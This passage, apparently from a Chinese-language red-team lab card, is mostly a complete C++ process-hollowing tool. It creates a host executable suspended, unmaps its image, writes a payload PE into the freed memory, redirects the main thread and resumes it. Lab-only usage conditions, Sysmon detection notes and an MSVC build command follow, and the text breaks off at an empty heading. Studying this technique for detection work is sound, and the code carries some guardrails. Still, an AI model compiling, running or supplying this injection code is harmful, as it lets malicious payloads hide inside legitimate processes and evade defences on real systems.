        const char* lits[] = {"true", "false", "null"};
        for (const char* lit : lits) {
            size_t n = std::strlen(lit);
            if (s_.compare(p_, n, lit) == 0) { p_ += n; return true; }
        }
        return false;
    }
    const std::string& s_; size_t p_ = 0;
};

// ---------- 配置合并（D02 第 3 节：命令行 > 环境变量 > JSON > 编译宏） ----------
struct Options {
    std::string host = CSKF_HOST_EXE_DEFAULT, payload = CSKF_PAYLOAD_PE_DEFAULT;
    std::string log = CSKF_LOG_LEVEL_DEFAULT, config = CSKF_CONFIG_DEFAULT;
    unsigned int wait_ms = 5000;
    bool host_set = false, payload_set = false, log_set = false, config_explicit = false;
    bool selftest = false, help = false;
};
const char* env_nonempty(const char* name) {
    const char* v = std::getenv(name);
    return (v && *v) ? v : nullptr;
}
bool read_config(const std::string& path, JsonDoc& doc, int& ec, std::string& err) {
    std::ifstream in(path, std::ios::binary);
    if (!in) { ec = 1; err = "E_ARG: explicit config file missing or unreadable"; return false; }
    std::vector<char> raw((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    if (raw.empty() || raw.size() > kMaxConfigBytes) { ec = 3; err = "E_JSON: empty or >1 MiB"; return false; }
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF &&
        static_cast<unsigned char>(raw[1]) == 0xBB && static_cast<unsigned char>(raw[2]) == 0xBF) {
        ec = 3; err = "E_JSON: UTF-8 BOM not allowed"; return false;
    }
    std::string text(raw.begin(), raw.end()); std::wstring probe;
    if (!utf8_to_wide(text, probe)) { ec = 3; err = "E_JSON: invalid UTF-8"; return false; }
    doc = JsonParser(text).parse();
    if (doc.bad || doc.dup) {
        ec = 3; err = std::string("E_JSON: ") + (doc.dup ? "duplicate key" : doc.why.c_str());
        return false;
    }
    return true;
}
bool parse_cli(int argc, char** argv, Options& o, std::string& err) {
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto need = [&](std::string& dst) -> bool {
            if (i + 1 >= argc) { err = "E_ARG: missing value for " + a; return false; }
            dst = argv[++i]; return true;
        };
        if (a == "--help") o.help = true;
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--host") { if (!need(o.host)) return false; o.host_set = true; }
        else if (a == "--payload") { if (!need(o.payload)) return false; o.payload_set = true; }
        else if (a == "--log-level") { if (!need(o.log)) return false; o.log_set = true; }
        else if (a == "--config") { if (!need(o.config)) return false; o.config_explicit = true; }
        else if (a == "--wait-ms") {
            std::string v; if (!need(v)) return false;
            if (v.empty() || v.size() > 10 || v.find_first_not_of("0123456789") != std::string::npos ||
                std::strtoul(v.c_str(), nullptr, 10) < 100 || std::strtoul(v.c_str(), nullptr, 10) > 600000) {
                err = "E_ARG: --wait-ms must be 100..600000"; return false;
            }
            o.wait_ms = static_cast<unsigned int>(std::strtoul(v.c_str(), nullptr, 10));
        } else { err = "E_ARG: unknown argument " + a; return false; }
    }
    return true;
}
int merge_config(int argc, char** argv, Options& o, std::string& err) {
    if (!parse_cli(argc, argv, o, err)) return 1;
    if (o.help) return 0;
    if (!o.config_explicit) {
        if (const char* e = env_nonempty("CSKF_CONFIG")) { o.config = e; o.config_explicit = true; }
    }
    JsonDoc doc;
    if (o.config_explicit) {
        int ec = 0;
        if (!read_config(o.config, doc, ec, err)) return ec;
    } else if (std::ifstream(o.config, std::ios::binary).good()) {
        int ec = 0;
        if (!read_config(o.config, doc, ec, err)) return ec;
    }
    int unknown = 0;
    const char* known[] = {"host_exe", "payload_pe", "log_level"};
    for (const auto& kv : doc.f) {
        bool ok = false;
        for (const char* k : known) if (kv.first == k) { ok = true; break; }
        if (!ok) ++unknown;
    }
    if (unknown) emit_log("WARN", "config.unknown", 0,
                          "config: " + std::to_string(unknown) + " unknown field(s) ignored");
    // 命令行已是最高优先级，不能被 JSON/环境变量覆盖。
    auto pick = [&](const char* field, const char* env, std::string& dst, bool cli, bool& set) -> int {
        if (cli) { set = true; return 0; }
        auto it = doc.f.find(field);
        if (it != doc.f.end()) {
            if (!it->second.str) { err = std::string("E_VERIFY: JSON field ") + field + " must be a string"; return 3; }
            dst = it->second.text; set = true;
        }
        if (const char* v = env_nonempty(env)) { dst = v; set = true; }
        return 0;
    };
    int ec = pick("host_exe", "CSKF_HOST_EXE", o.host, o.host_set, o.host_set);
    if (!ec) ec = pick("payload_pe", "CSKF_PAYLOAD_PE", o.payload, o.payload_set, o.payload_set);
    if (!ec) ec = pick("log_level", "CSKF_LOG_LEVEL", o.log, o.log_set, o.log_set);
    if (ec) return ec;
    if (!o.host_set || !o.payload_set) return 1; // 编译宏默认值仅为占位符
    std::wstring w1, w2;
    if (o.host.empty() || o.payload.empty() || o.host.size() > kMaxPathChars ||
        o.payload.size() > kMaxPathChars || !utf8_to_wide(o.host, w1) ||
        !utf8_to_wide(o.payload, w2) || !_wcsicmp(w1.c_str(), w2.c_str())) {
        err = "E_ARG: invalid host_exe/payload_pe (1..260 UTF-8 chars, distinct)"; return 1;
    }
    if (level_value(o.log.c_str()) < 0) { err = "E_ARG: invalid log_level"; return 1; }
    g_log_level = level_value(o.log.c_str());
    return 0;
}

// ---------- PE 头解析与安全校验（仅读取，不执行） ----------
uint16_t rd16(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint16_t>(b[o]) | (static_cast<uint16_t>(b[o + 1]) << 8); }
uint32_t rd32(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint32_t>(rd16(b, o)) | (static_cast<uint32_t>(rd16(b, o + 2)) << 16); }
uint64_t rd64(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint64_t>(rd32(b, o)) | (static_cast<uint64_t>(rd32(b, o + 4)) << 32); }
void wr64(std::vector<uint8_t>& b, size_t o, uint64_t v) {
    for (int k = 0; k < 8; ++k) b[o + static_cast<size_t>(k)] = static_cast<uint8_t>((v >> (8 * k)) & 0xFF);
}
uint64_t align_up(uint64_t v, uint64_t a) { return a ? ((v + a - 1) / a) * a : v; }
bool is_pow2(uint64_t v) { return v != 0 && (v & (v - 1)) == 0; }
struct PeInfo {
    uint64_t image_base = 0;
    uint32_t size_of_image = 0, size_of_headers = 0, entry_rva = 0;
    uint32_t sec_align = 0, file_align = 0;
    uint16_t subsystem = 0, characteristics = 0, num_sections = 0;
    size_t sec_off = 0;
    uint32_t import_rva = 0, import_size = 0, reloc_rva = 0, reloc_size = 0;
    uint32_t delay_rva = 0, clr_rva = 0;
    std::vector<IMAGE_SECTION_HEADER> sections;
};
// PE32+ 可选头关键偏移：Magic +0、AddressOfEntryPoint +0x10、ImageBase +0x18、
// SectionAlignment +0x20、FileAlignment +0x24、SizeOfImage +0x38、SizeOfHeaders +0x3C、
// Subsystem +0x44、NumberOfRvaAndSizes +0x6C、DataDirectory[16] +0x70。
bool parse_pe64(const std::vector<uint8_t>& b, PeInfo& p, std::string& err) {
    if (b.size() < 0x40 || rd16(b, 0) != 0x5A4D) { err = "missing DOS MZ"; return false; }
    uint32_t lfanew = rd32(b, 0x3C); // DOS 头 +0x3C
    if (lfanew < 0x40 || lfanew > 0x1000000 || static_cast<uint64_t>(lfanew) + 136 > b.size()) {
        err = "invalid e_lfanew or truncated NT headers"; return false;
    }
    size_t nt = lfanew;
    if (rd32(b, nt) != 0x00004550) { err = "missing PE\\0\\0"; return false; }
    uint16_t machine = rd16(b, nt + 4);
    p.num_sections = rd16(b, nt + 6);
    uint16_t opt_size = rd16(b, nt + 20);
    p.characteristics = rd16(b, nt + 22);
    if (machine != IMAGE_FILE_MACHINE_AMD64 || p.num_sections == 0 || p.num_sections > 96 ||
        opt_size != 0xF0 || !(p.characteristics & IMAGE_FILE_EXECUTABLE_IMAGE) ||
        (p.characteristics & IMAGE_FILE_DLL)) {
        err = "not an AMD64 PE32+ non-DLL executable, or invalid section count"; return false;
    }
    size_t opt = nt + 24; // COFF 头 20 字节
    if (rd16(b, opt) != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { err = "optional magic != 0x20B"; return false; }
    p.entry_rva = rd32(b, opt + 0x10);
    p.image_base = rd64(b, opt + 0x18);
    p.sec_align = rd32(b, opt + 0x20);
    p.file_align = rd32(b, opt + 0x24);
    p.size_of_image = rd32(b, opt + 0x38);
    p.size_of_headers = rd32(b, opt + 0x3C);
    p.subsystem = rd16(b, opt + 0x44);
    if (rd32(b, opt + 0x6C) < 16) { err = "NumberOfRvaAndSizes < 16"; return false; }
    // SizeOfImage 合理性：页对齐、≥0x1000、≤64 MiB，且节对齐/文件对齐为合法 2 的幂。
    if (p.sec_align < 0x1000 || !is_pow2(p.sec_align) || p.file_align < 0x200 ||
        p.file_align > 0x10000 || !is_pow2(p.file_align) || p.sec_align < p.file_align ||
        p.size_of_image < 0x1000 || p.size_of_image > kMaxFileBytes ||
        (p.size_of_image % p.sec_align) != 0 || p.size_of_image < p.size_of_headers ||
        p.entry_rva == 0 || p.entry_rva >= p.size_of_image ||
        (p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_CUI && p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_GUI)) {
        err = "implausible SizeOfImage/alignment/entry/subsystem"; return false;
    }
    p.sec_off = opt + opt_size;
    uint64_t hdr_end = static_cast<uint64_t>(p.sec_off) + static_cast<uint64_t>(p.num_sections) * 40;
    if (p.size_of_headers < hdr_end || p.size_of_headers > p.size_of_image ||
        p.size_of_headers > b.size()) { err = "implausible SizeOfHeaders"; return false; }
    auto dir_rva = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8); };
    auto dir_sz = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8 + 4); };
    p.import_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_IMPORT);
    p.import_size = dir_sz(IMAGE_DIRECTORY_ENTRY_IMPORT);
    p.reloc_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_BASERELOC);
    p.reloc_size = dir_sz(IMAGE_DIRECTORY_ENTRY_BASERELOC);
    p.delay_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT);
    p.clr_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR);
    for (size_t i = 0; i < p.num_sections; ++i) {
        IMAGE_SECTION_HEADER sh{};
        std::memcpy(&sh, b.data() + p.sec_off + i * 40, sizeof(sh)); // 按值拷贝，避免未对齐访问
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), p.sec_align);
        if (sh.VirtualAddress < p.size_of_headers || (sh.VirtualAddress % p.sec_align) != 0 ||
            span == 0 || static_cast<uint64_t>(sh.VirtualAddress) + span > p.size_of_image ||
            (sh.SizeOfRawData > 0 && ((sh.PointerToRawData % p.file_align) != 0 ||
             static_cast<uint64_t>(sh.PointerToRawData) + sh.SizeOfRawData > b.size()))) {
            err = "section RVA/file offset out of bounds"; return false;
        }
        p.sections.push_back(sh);
    }
    return true;
}
// 护栏：拒绝系统目录与 Program Files 下的文件，确保操作对象只是自备测试文件。
bool in_protected_dir(const std::wstring& path) {
    wchar_t d[MAX_PATH + 1]{};
    DWORD n = GetWindowsDirectoryW(d, MAX_PATH);
    if (n > 0 && n < MAX_PATH) {
        std::wstring w = d;
        if (!_wcsnicmp(path.c_str(), w.c_str(), w.size()) &&
            (path.size() == w.size() || path[w.size()] == L'\\')) return true;
    }
    n = GetSystemDirectoryW(d, MAX_PATH);
    if (n > 0 && n < MAX_PATH) {
        std::wstring s = d;
        if (!_wcsnicmp(path.c_str(), s.c_str(), s.size()) &&
            (path.size() == s.size() || path[s.size()] == L'\\')) return true;
    }
    const wchar_t* vars[] = {L"ProgramFiles", L"ProgramFiles(x86)"};
    for (const wchar_t* var : vars) {
        DWORD len = GetEnvironmentVariableW(var, d, MAX_PATH);
        if (len > 0 && len < MAX_PATH) {
            std::wstring pf = d;
            if (!_wcsnicmp(path.c_str(), pf.c_str(), pf.size()) &&
                (path.size() == pf.size() || path[pf.size()] == L'\\')) return true;
        }
    }
    return false;
}
bool load_file(const std::wstring& path, std::vector<uint8_t>& out, DWORD& e) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { e = GetLastError(); return false; }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || static_cast<uint64_t>(sz.QuadPart) > kMaxFileBytes) {
        e = ERROR_FILE_INVALID; CloseHandle(h); return false;
    }
    out.resize(static_cast<size_t>(sz.QuadPart));
    DWORD got = 0;
    BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
    e = ok ? 0 : GetLastError();
    CloseHandle(h);
    if (!ok || got != out.size()) { e = ERROR_READ_FAULT; return false; }
    return true;
}
bool resolve_nt(NtApi& a) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    a.query = reinterpret_cast<FnQueryInfo>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    a.read = reinterpret_cast<FnReadMem>(GetProcAddress(ntdll, "NtReadVirtualMemory"));
    a.unmap = reinterpret_cast<FnUnmapView>(GetProcAddress(ntdll, "NtUnmapViewOfSection"));
    return a.query && a.read && a.unmap;
}
// 守卫：ResumeThread 之前失败时强制终止挂起子进程并释放远程页，然后关闭句柄。
struct ProcessGuard {
    HANDLE hProcess = nullptr, hThread = nullptr;
    PVOID remote = nullptr;
    bool resumed = false;
    ProcessGuard() = default;
    ProcessGuard(const ProcessGuard&) = delete;
    ProcessGuard& operator=(const ProcessGuard&) = delete;
    ~ProcessGuard() {
        if (hProcess && !resumed) {
            TerminateProcess(hProcess, 1);
            WaitForSingleObject(hProcess, 5000);
            if (remote) VirtualFreeEx(hProcess, remote, 0, MEM_RELEASE);
            emit_log("WARN", "terminate.ok", 2, "suspended child terminated on failure path");
        }
        if (hThread) CloseHandle(hThread);
        if (hProcess) CloseHandle(hProcess);
    }
};
DWORD section_protect(DWORD ch) {
    bool x = (ch & IMAGE_SCN_MEM_EXECUTE) != 0, r = (ch & IMAGE_SCN_MEM_READ) != 0,
         w = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    if (!r && !w && !x) return PAGE_NOACCESS;
    if (x && w) return PAGE_EXECUTE_READWRITE;
    if (x && r) return PAGE_EXECUTE_READ;
    if (x) return PAGE_EXECUTE;
    return w ? PAGE_READWRITE : PAGE_READONLY;
}
// 本地拼装 PE 映像并按 .reloc 修正绝对地址；delta=0（同基址）时无需重定位。
bool build_image(const std::vector<uint8_t>& file, const PeInfo& p, uint64_t target,
                 std::vector<uint8_t>& img, std::string& err) {
    img.assign(p.size_of_image, 0); // 未写入的 BSS 与节间填充为零
    std::memcpy(img.data(), file.data(), p.size_of_headers);
    for (const auto& sh : p.sections)
        if (sh.SizeOfRawData > 0)
            std::memcpy(img.data() + sh.VirtualAddress, file.data() + sh.PointerToRawData, sh.SizeOfRawData);
    const int64_t delta = static_cast<int64_t>(target) - static_cast<int64_t>(p.image_base);
    if (delta == 0) return true;
    if (p.reloc_rva == 0 || p.reloc_size == 0 || (p.characteristics & IMAGE_FILE_RELOCS_STRIPPED)) {
        err = "E_VERIFY: relocation required but table missing or stripped"; return false;
    }
    const uint64_t end = static_cast<uint64_t>(p.reloc_rva) + p.reloc_size;
    if (end > p.size_of_image) { err = "E_VERIFY: reloc directory outside image"; return false; }
    // IMAGE_BASE_RELOCATION 块：VirtualAddress +0(4B)、SizeOfBlock +4(4B)，之后为 WORD 项；
    // 高 4 位类型：0=ABSOLUTE 跳过，10=DIR64 对 8 字节值加 delta；其它类型不支持。
    for (uint64_t off = p.reloc_rva; off + 8 <= end;) {
        uint32_t page = rd32(img, static_cast<size_t>(off));
        uint32_t sz = rd32(img, static_cast<size_t>(off + 4));
        if (sz < 8 || (sz & 1) || off + sz > end) { err = "E_VERIFY: malformed .reloc block"; return false; }
        for (uint64_t e = off + 8; e + 2 <= off + sz; e += 2) {
            uint16_t entry = rd16(img, static_cast<size_t>(e));
            uint16_t type = static_cast<uint16_t>(entry >> 12), fix = static_cast<uint16_t>(entry & 0x0FFF);
            if (type == IMAGE_REL_BASED_ABSOLUTE) continue;
            uint64_t va = static_cast<uint64_t>(page) + fix;
            if (type != IMAGE_REL_BASED_DIR64 || va + 8 > p.size_of_image) {
                err = "E_VERIFY: unsupported reloc type or out-of-range fixup"; return false;
            }
            wr64(img, static_cast<size_t>(va),
                 static_cast<uint64_t>(static_cast<int64_t>(rd64(img, static_cast<size_t>(va))) + delta));
        }
        off += sz;
    }
    return true;
}

int run_selftest(const Options& o, const std::wstring& hw, const std::wstring& pw) {
    emit_log("INFO", "selftest.begin", 0, "offline self-test started; no process touched");
    std::vector<uint8_t> hb, pb; DWORD e = 0; PeInfo hp, pp; std::string err;
    if (!load_file(hw, hb, e)) return 1;
    if (!parse_pe64(hb, hp, err)) {
        emit_log("ERROR", "selftest.log", 3, "host PE check failed", err_code("E_VERIFY", err)); return 3;
    }
    if (!load_file(pw, pb, e)) return 1;
    if (!parse_pe64(pb, pp, err)) {
        emit_log("ERROR", "selftest.log", 3, "payload PE check failed", err_code("E_VERIFY", err)); return 3;
    }
    emit_log("INFO", "selftest.log", 0, "log line format ok", "", 92);
    emit_log("INFO", "selftest.ok", 0, "config and PE headers verified: host=" + o.host + " payload=" + o.payload);
    return 0;
}

int run_hollow(const Options& o, const std::wstring& hw, const std::wstring& pw) {
    auto fail = [](int rc, const char* ev, const std::string& msg, const char* code) -> int {
        emit_log("ERROR", ev, rc, msg, err_code(code, msg)); return rc;
    };
    if (in_protected_dir(hw) || in_protected_dir(pw))
        return fail(1, "fatal", "E_ARG: host_exe/payload_pe must be self-provided lab files outside system directories", "E_ARG");
    std::vector<uint8_t> host_file, payload_file; DWORD e = 0; std::string err;
    if (!load_file(hw, host_file, e)) return fail(1, "fatal", "host_exe not readable: " + win_err(e), "E_NOT_FOUND");
    if (!load_file(pw, payload_file, e)) return fail(1, "fatal", "payload_pe not readable: " + win_err(e), "E_NOT_FOUND");
    PeInfo hp, pp;
    if (!parse_pe64(host_file, hp, err)) return fail(3, "fatal", "host_exe PE invalid: " + err, "E_VERIFY");
    if (!parse_pe64(payload_file, pp, err)) return fail(3, "fatal", "payload_pe PE invalid: " + err, "E_VERIFY");
    // 本卡不解析导入表，仅接受无外部导入的最小测试 PE。
    if (pp.import_rva || pp.import_size || pp.delay_rva || pp.clr_rva)
        return fail(3, "fatal", "payload has imports/delay imports/CLR header; use a minimal PE without external imports", "E_VERIFY");
    emit_log("INFO", "pe.payload", 0, "PE32+ AMD64 verified: size_of_image=" + hex64(pp.size_of_image) +
             " sections=" + std::to_string(pp.num_sections) + " entry_rva=" + hex64(pp.entry_rva) +
             " preferred_base=" + hex64(pp.image_base));
    NtApi api;
    if (!resolve_nt(api)) return fail(2, "fatal", "failed to resolve ntdll exports", "E_INTERNAL");

    // CREATE_SUSPENDED：PEB 已建立，主线程停在 ntdll!LdrpInitializeProcess 之前。
    std::wstring cmd = L"\"" + hw + L"\"";
    std::vector<wchar_t> mutable_cmd(cmd.begin(), cmd.end()); mutable_cmd.push_back(0);
    STARTUPINFOW si{}; si.cb = sizeof(si); PROCESS_INFORMATION pi{};
    if (!CreateProcessW(hw.c_str(), mutable_cmd.data(), nullptr, nullptr, FALSE,
                        CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
        e = GetLastError();
        return fail(e == ERROR_ACCESS_DENIED ? 4 : 2, "create.suspended",
                    "CreateProcessW failed: " + win_err(e), e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL");
    }
    ProcessGuard guard; guard.hProcess = pi.hProcess; guard.hThread = pi.hThread;
    emit_log("INFO", "create.suspended", 0, "host created suspended: pid=" +
             std::to_string(pi.dwProcessId) + " tid=" + std::to_string(pi.dwThreadId));

    // NtQueryInformationProcess(0)：缓冲区需 0x30 字节，不足返回 STATUS_INFO_LENGTH_MISMATCH(0xC0000004)。
    MyPbi pbi{}; ULONG ret = 0;
    NTSTATUS st = api.query(guard.hProcess, kProcessBasicInformation, &pbi, sizeof(pbi), &ret);
    if (st != kOk || ret != sizeof(pbi) || !pbi.PebBaseAddress) {
        int rc = nt_rc(st);
        return fail(rc, "pbi.ok", "NtQueryInformationProcess failed: " + nt_err(st) +
                    " ret=" + std::to_string(ret), rc == 4 ? "E_PERM" : "E_INTERNAL");
    }
    // NtReadVirtualMemory：读子进程 PEB+0x10 的 ImageBaseAddress(8B)；此调用需要 PROCESS_VM_READ(0x10)。
    PVOID host_base = nullptr; SIZE_T got = 0;
    PVOID field = static_cast<BYTE*>(pbi.PebBaseAddress) + kPebImageBaseOffsetX64;
    st = api.read(guard.hProcess, field, &host_base, sizeof(host_base), &got);
    if (st != kOk || got != sizeof(host_base) || !host_base) {
        int rc = nt_rc(st);
        return fail(rc, "peb.read", "NtReadVirtualMemory(PEB+0x10) failed: " + nt_err(st),
                    rc == 4 ? "E_PERM" : "E_INTERNAL");
    }
    const uint64_t target = reinterpret_cast<uint64_t>(host_base);
    emit_log("INFO", "peb.read", 0, "PEB ImageBaseAddress read: peb=" +
             hex64(reinterpret_cast<uint64_t>(pbi.PebBaseAddress)) + " image_base=" + hex64(target));

    // NtUnmapViewOfSection：解除宿主原映像；STATUS_NOT_MAPPED_VIEW(0xC0000019) 等均按失败处理。
    st = api.unmap(guard.hProcess, host_base);
    if (st != kOk) {
        int rc = nt_rc(st);
        return fail(rc, "unmap.ok", "NtUnmapViewOfSection failed: " + nt_err(st) +
                    (st == kNotMappedView ? " (STATUS_NOT_MAPPED_VIEW)" : ""),
                    rc == 4 ? "E_PERM" : "E_INTERNAL");
    }
    // VirtualAllocEx：在原基址申请 SizeOfImage，需 PROCESS_VM_OPERATION(0x8)。
    LPVOID alloc = VirtualAllocEx(guard.hProcess, host_base, pp.size_of_image,
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!alloc) {
        e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
        return fail(rc, "alloc.ok", "VirtualAllocEx failed: " + win_err(e), rc == 4 ? "E_PERM" : "E_INTERNAL");
    }
    guard.remote = alloc;
    if (alloc != host_base) return fail(2, "alloc.ok", "VirtualAllocEx base changed: " +
                                       hex64(reinterpret_cast<uint64_t>(alloc)), "E_INTERNAL");
    emit_log("INFO", "unmap.ok", 0, "original image unmapped and replaced allocation at " + hex64(target));

    std::vector<uint8_t> img;
    if (!build_image(payload_file, pp, target, img, err)) return fail(3, "image.ready", err, "E_VERIFY");
    emit_log("INFO", "image.ready", 0, "local image built: delta=" +
             std::to_string(static_cast<int64_t>(target) - static_cast<int64_t>(pp.image_base)));

    // WriteProcessMemory：先 PE 头（SizeOfHeaders），再逐节；需 PROCESS_VM_WRITE|VM_OPERATION(0x28)。
    BYTE* base = static_cast<BYTE*>(host_base); SIZE_T written = 0;
    if (!WriteProcessMemory(guard.hProcess, base, img.data(), pp.size_of_headers, &written) ||
        written != pp.size_of_headers) {
        e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : (written != pp.size_of_headers ? 3 : 2);
        return fail(rc, "write.headers", "PE headers write failed: " + win_err(e) +
                    " written=" + std::to_string(written), rc == 4 ? "E_PERM" : (rc == 3 ? "E_VERIFY" : "E_INTERNAL"));
    }
    emit_log("INFO", "write.headers", 0, "PE headers written", static_cast<long long>(written));
    for (const auto& sh : pp.sections) {
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), pp.sec_align);
        if (span > pp.size_of_image - sh.VirtualAddress) span = pp.size_of_image - sh.VirtualAddress;
        if (!span) continue;
        if (!WriteProcessMemory(guard.hProcess, base + sh.VirtualAddress,
                                img.data() + sh.VirtualAddress, static_cast<SIZE_T>(span), &written) ||
            written != span) {
            e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : (written != span ? 3 : 2);
            return fail(rc, "write.section", "section write failed: rva=" + hex64(sh.VirtualAddress) +
                        " " + win_err(e), rc == 4 ? "E_PERM" : (rc == 3 ? "E_VERIFY" : "E_INTERNAL"));
        }
    }
    // 保护降权：头 PAGE_READONLY，各节按 IMAGE_SCN_MEM_* 设置，避免留下 RWX 私有页；随后刷新指令缓存。
    DWORD old = 0;
    if (!VirtualProtectEx(guard.hProcess, base, pp.size_of_headers, PAGE_READONLY, &old))
        return fail(2, "protect.ok", "VirtualProtectEx(headers) failed: " + win_err(GetLastError()), "E_INTERNAL");
    for (const auto& sh : pp.sections) {
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), pp.sec_align);
        if (span > pp.size_of_image - sh.VirtualAddress) span = pp.size_of_image - sh.VirtualAddress;
        if (span && !VirtualProtectEx(guard.hProcess, base + sh.VirtualAddress,
                                      static_cast<SIZE_T>(span), section_protect(sh.Characteristics), &old))
            return fail(2, "protect.ok", "VirtualProtectEx(section) failed: " + win_err(GetLastError()), "E_INTERNAL");
    }
    FlushInstructionCache(guard.hProcess, base, pp.size_of_image);
    emit_log("INFO", "flush.ok", 0, "section protections applied and instruction cache flushed");

    // 取主线程上下文，写 Rcx = 基址 + AddressOfEntryPoint(EA)，再 ResumeThread。
    CONTEXT ctx{}; ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(guard.hThread, &ctx))
        return fail(2, "context.ok", "GetThreadContext failed: " + win_err(GetLastError()), "E_INTERNAL");
    const uint64_t entry = target + pp.entry_rva;
    ctx.Rcx = static_cast<DWORD64>(entry); // x64 经典写法：Rcx 承载用户态启动入口地址
    if (!SetThreadContext(guard.hThread, &ctx))
        return fail(2, "context.ok", "SetThreadContext failed: " + win_err(GetLastError()), "E_INTERNAL");
    DWORD prev = ResumeThread(guard.hThread); // 返回旧挂起计数，预期 1；-1 表示失败
    if (prev == static_cast<DWORD>(-1))
        return fail(2, "thread.resumed", "ResumeThread failed: " + win_err(GetLastError()), "E_INTERNAL");
    guard.resumed = true; // 之后由等待分支负责终止测试子进程，守卫不再干预
    // 守卫仍持有进程句柄；成功退出时作用域析构关闭 hThread/hProcess。
    emit_log("INFO", "thread.resumed", 0, "main thread resumed: entry=" + hex64(entry) +
             " prev_suspend_count=" + std::to_string(prev));

    DWORD wr = WaitForSingleObject(guard.hProcess, o.wait_ms);
    if (wr == WAIT_OBJECT_0) {
        DWORD code = 0;
        if (!GetExitCodeProcess(guard.hProcess, &code))
            return fail(2, "process.exited", "GetExitCodeProcess failed: " + win_err(GetLastError()), "E_INTERNAL");
        emit_log("INFO", "process.exited", code == 0 ? 0 : 2,
                 "child exited: exit_code=" + std::to_string(code),
                 code == 0 ? "" : err_code("E_INTERNAL", "payload exit_code != 0"));
        return code == 0 ? 0 : 2;
    }
    // 等待超时或失败：终止本卡挂起创建的测试子进程，避免残留受篡改进程。
    e = GetLastError();
    TerminateProcess(guard.hProcess, 1);
    WaitForSingleObject(guard.hProcess, 5000);
    return fail(2, "terminate.ok", "child did not exit within wait_ms; terminated own test child: " +
                win_err(e), wr == WAIT_TIMEOUT ? "E_TIMEOUT" : "E_INTERNAL");
}

} // namespace

int main(int argc, char** argv) {
    Options o; std::string err;
    int ec = merge_config(argc, argv, o, err);
    if (ec) {
        emit_log("ERROR", "fatal", ec,
                 err.empty() ? std::string("config failed") : err,
                 err.empty() ? std::string("") : err);
        return ec;
    }
    if (o.help) {
        std::printf("Usage: ProcessHollowing [--host PATH] [--payload PATH] [--config PATH] "
                    "[--log-level DEBUG|INFO|WARN|ERROR] [--wait-ms 100..600000] [--selftest] [--help]\n"
                    "Config priority: CLI > CSKF_* env > JSON > compile-time macro defaults.\n"
                    "Only self-provided harmless AMD64 PE32+ test files in a lab directory.\n");
        return 0;
    }
    std::wstring hw, pw;
    if (!utf8_to_wide(o.host, hw) || !utf8_to_wide(o.payload, pw)) {
        emit_log("ERROR", "fatal", 1, "invalid UTF-8 path", err_code("E_ARG", "utf8_to_wide")); return 1;
    }
    emit_log("INFO", "config.loaded", 0, "config loaded: host=" + o.host +
             " payload=" + o.payload + " wait_ms=" + std::to_string(o.wait_ms) +
             " log_level=" + o.log + (o.selftest ? " selftest=1" : " selftest=0"));
    try {
        return o.selftest ? run_selftest(o, hw, pw) : run_hollow(o, hw, pw);
    } catch (const std::exception& ex) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + ex.what(),
                 err_code("E_INTERNAL", "exception")); return 2;
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception",
                 err_code("E_INTERNAL", "exception")); return 2;
    }
}
```
条件：仅在已授权隔离靶场或自有测试虚拟机使用；`<HOST_EXE>` 与 `<PAYLOAD_PE>` 均为操作者自备无害 AMD64 PE32+ 测试文件，位于非系统目录，位数一致且载荷无外部导入；运行前可用 `--selftest` 做离线校验；禁止对系统进程、PPL/受保护进程、第三方进程或生产主机运行，禁止提交编译产物、样例 PE 与真实恶意载荷。
检测/噪声：一次成功运行产生 Sysmon 1/4688（`<HOST_EXE>` 挂起创建）、10（本程序打开子进程，掩码含 `PROCESS_QUERY_INFORMATION|PROCESS_VM_READ` 与后续 `PROCESS_VM_OPERATION|PROCESS_VM_WRITE`）、25（ProcessTampering，若 Sysmon 版本与配置覆盖），并伴随 `NtUnmapViewOfSection`、`VirtualAllocEx`、跨进程写入、`SetThreadContext` 与模块/映像哈希不一致；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessHollowing.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `ProcessHollowing.exe`，编译产物不提交）。

## 预期行为与失败分支

